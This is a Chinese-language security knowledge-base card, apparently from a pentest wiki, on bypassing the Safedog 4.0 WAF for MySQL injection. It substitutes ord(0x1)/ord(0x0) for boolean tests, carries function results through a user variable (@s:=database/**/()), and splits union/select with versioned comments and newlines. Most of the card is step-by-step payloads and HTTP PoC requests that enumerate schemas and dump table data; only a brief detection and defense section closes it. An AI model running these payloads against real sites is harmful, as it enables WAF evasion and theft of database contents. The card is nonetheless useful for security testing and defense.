---
id: web-generic-sqli-safedog-ord-boolean-user-variable-function-bypass
title: 安全狗 4.0 注入：ord(0x1)/ord(0x0) 替代 1=1 布尔条件，@s:= 变量承接 database()/user() 绕过函数名过滤
type: scenario
domain: web
path: web/generic/sqli
technique: safedog-ord-boolean-user-variable-bypass
tags:
- sqli
- mysql
- waf-bypass
- safedog
- boolean
- user-variable
- union
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1194
  verified_at: '2026-12-13T22:56:24+08:00'
  notes: 已对照原文与15张图片逐项核对：4.0.26550版本、user2.php源码、and 1=1/order by/union select被拦、ord(0x1)/ord(0x0)真假、注释+空语句+换行载体、train库msg/users表与admin/test数据、@s:=database/**/()回显train、@s:=user/**/()回显root@localhost均吻合；dedup瞬时锁空后人工检索无同型卡；4.0.26550为测试版本未填affected_versions；未复测payload
url: /docs/web/generic/sqli/web-generic-sqli-safedog-ord-boolean-user-variable-function-bypass/
draft: false
kb_aliases:
- 安全狗 ord(0x1) 绕过
- and ord(0x1)
- '@s:=database()'
- 安全狗函数名过滤绕过
- 全方面绕过安全狗注入
---

## 一句话结论

安全狗 4.0.26550（Apache 版）拦截 `and 1=1` 与 `database(`/`user(` 等函数调用时，可用 `and ord(0x1)`/`and ord(0x0)`（ord 返回 1/0，MySQL 按真/假处理）替代布尔条件，用 MySQL 用户变量 `@s:=database/**/()` 承接函数结果（赋值表达式本身为真值，且 `/**/` 拆开函数名与括号）；配合 `/*!union*/ /*!*/ --+1%0Aselect` 的注释 + 空语句 + 换行结构即可完成完整拖库。

## 原理

- 安全狗按 `and 1=1`、`database(`、`user(` 等字面量模式拦截；`ord(0x1)` 不含比较式，规则不命中，而 MySQL 的 `ord(0x1)` 返回 1（非零为真）、`ord(0x0)` 返回 0（假），在 WHERE/AND 布尔上下文中与 `1=1`/`1=2` 等价。
- `@s:=database()` 是 MySQL 用户变量赋值表达式；作为 SELECT 列时回显 `database()` 的值（非空字符串为真值），且 `database/**/()` 用注释隔开函数名与括号，绕过 `database\(` 正则。
- union/order 的载体结构：`/*!union*/` 是可执行注释（MySQL 执行 union、WAF 当注释），`/*!*/` 空版本注释、`--+` 行注释与 `%0A` 换行把 union 与 select、order 与 by 的邻接关系拆开；该载体与既有安全狗卡一致，本卡用它承载上述替代原语。
- 数据提取时把 `schema_name`/`table_name`/`column_name`/`username` 也包进 `/*!...*/`，`from` 同样处理，库/表名用 hex 编码避免引号。

## 触发条件

- MySQL 注入点，WAF 为安全狗 4.0.26550（Apache 版，原文称最新版）或规则相近版本。
- `and 1=1` 与 `database()`/`user()` 等被拦；联合查询列数已知且结果可回显。
- 原文环境：PHPStudy + 自写 user2.php（`SELECT * FROM users WHERE username='$name'`）。

## 利用步骤

1. 确认 `and 1=1` 被拦；`and ord(0x1)` 返回正常行（真）、`and ord(0x0)` 返回空（假），建立布尔 oracle。
2. 判断列数：`order /*|--|*/--+%20%0Aby 3%23`（无效字符注释 + 换行拆开 order/by）。
3. 确认回显位：`-1' /*!union*/ /*!*/ --+1%0Aselect 1,2,3 %23`（版本注释 union + 空语句 + 行注释 + 换行）。
4. 查库：`-1'/*!union*//*!*/--+1%0A%0ASELECT 1,2,concat(/*!schema_name*/) /*!from*/ information_schema.schemata--+*/%23`。
5. 查表/字段/数据：同结构换 `table_name`、`column_name`、`username`，`where table_schema=0x...`、`table_name=0x...` 用 hex。
6. 函数名被拦：`SELECT 1,@s:=database/**/(),1%23`、`SELECT 1,@s:=user/**/(),1%23` 直接回显库名/用户名。

## PoC

```http
# 布尔条件替代：ord(0x1) 为真、ord(0x0) 为假
GET /sql/user2.php?name=admin' and ord(0x1) --+ HTTP/1.1
GET /sql/user2.php?name=admin' and ord(0x0) --+ HTTP/1.1

# union 载体 + 列名包版本注释 + hex 表名
GET /sql/user2.php?name=-1'/*!union*//*!*/--+1%0A%0ASELECT 1,2,concat(/*!table_name*/) /*!from*/ information_schema.tables where table_schema=0x747261696E--+*/%23 HTTP/1.1

# 函数名过滤：用户变量承接
GET /sql/user2.php?name=-1'/*!union*//*!*/--+1%0ASELECT 1,@s:=database/**/(),1%23 HTTP/1.1
```

原文在安全狗 4.0.26550 上逐步截图验证：`and ord(0x1)` 回显 admin 行、`and ord(0x0)` 无结果、order by 与 union 绕过成功、最终查出 train 库的 msg/users 表与 users 字段及 admin/test 数据、`@s:=database/**/()` 回显 train、`@s:=user/**/()` 回显 root@localhost。

## 变体与关联

- 布尔条件还可用 `if()`、`CASE WHEN` 等替代；被过滤函数/关键字的通用替代原语见 [[web-generic-sqli-blind-filter-bypass-functions]]。
- 安全狗注释/版本注释/`#` 截断载体见 [[web-generic-sqli-safedog-inline-comment-newline-info-schema]] 与 [[web-generic-sqli-safedog-comment-parser-differential-regexp]]；`and/or+if` 奇数字符向量见 [[web-generic-sqli-safedog-and-or-if-odd-special-char-bypass]]。
- `ord()` 也可用于盲注逐字符比较（`ord(substr(...))`），与 hex/变量承接组合可进一步减少敏感函数出现。
- 长度型绕过（云锁垃圾数据填充）见 [[web-generic-sqli-yunsuo-garbage-padding-length-bypass]]。

## 检测与防御

- 防御：WAF 基于 SQL 词法/语法解析而非字面量正则，识别 `ord()` 布尔表达式与 `@var:=` 赋值；对可执行注释内容按代码检查。
- 检测：日志中出现 `and ord(0x`、`@s:=`、`/*!union*/`、`/*!schema_name*/` 等形态；同一来源高频 union/布尔探测。
- 边界：针对 2020 年前后的安全狗 4.0 规则；新版规则库可能已覆盖，实战需重新验证。
